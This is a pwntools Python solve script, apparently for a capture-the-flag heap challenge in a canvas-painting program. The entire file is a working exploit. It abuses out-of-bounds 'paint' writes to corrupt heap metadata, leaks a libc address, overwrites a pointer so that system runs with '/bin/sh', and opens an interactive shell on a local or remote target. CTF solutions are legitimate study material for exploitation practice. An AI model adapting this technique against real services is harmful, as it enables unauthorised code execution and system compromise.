from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]), ssl=True)
    return exe.process()

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def paint(x, y, color):
    sla(b'>', b'p' + str(x).encode() + b' ' + str(y).encode() + b' ' + hex(color)[2:].encode())

def new(x, y):
    sla(b'>', b'r' + str(x).encode() + b' ' + str(y).encode())

def edit(offset, value, x):
    tmp = abs(offset)
    x_o = (tmp // x) * (-1 if offset < 0 else 1)
    y_o = (tmp % x) * (-1 if offset < 0 else 1)
    paint(x_o, y_o, value)

def write8(offset, value, x):
    tmp = abs(offset)
    for i in range(8):
        x_o = (tmp // x) * (-1 if offset < 0 else 1)
        y_o = (tmp % x) * (-1 if offset < 0 else 1)
        paint(x_o, y_o, (value >> (i * 8)) & 0xff)
        tmp = abs(offset + i + 1)

def main():
    new(8, 10)
    new(10, 10)
    new(10, 10)
    new(10, 10)
    edit(-0x13f8, 0x40, 10)
    new(10, 10)
    write8(0x48, 0xa81, 10)
    sla(b'>', b'p' + b'0 0 ' + b'0' * 0xaf0)
    chall.recvuntil(b'Current canvas:')
    chall.recvuntil(b'\x11\x08\x00\x00\x00\x00\x00\x00\n')
    libc.address = int.from_bytes(chall.recv(6), 'little') - 0x203b20
    log.info(f'libc base: {hex(libc.address)}')
    write8(-8, 0x41, 10)
    write8(-0x13f0, 0x404080, 10)
    new(20, 20)
    write8(-0x80, libc.sym['system'], 20)
    write8(0, int.from_bytes(b'/bin/sh\x00', 'little'), 20)
    new(10, 10)
    check()

if __name__ == "__main__":
    main()
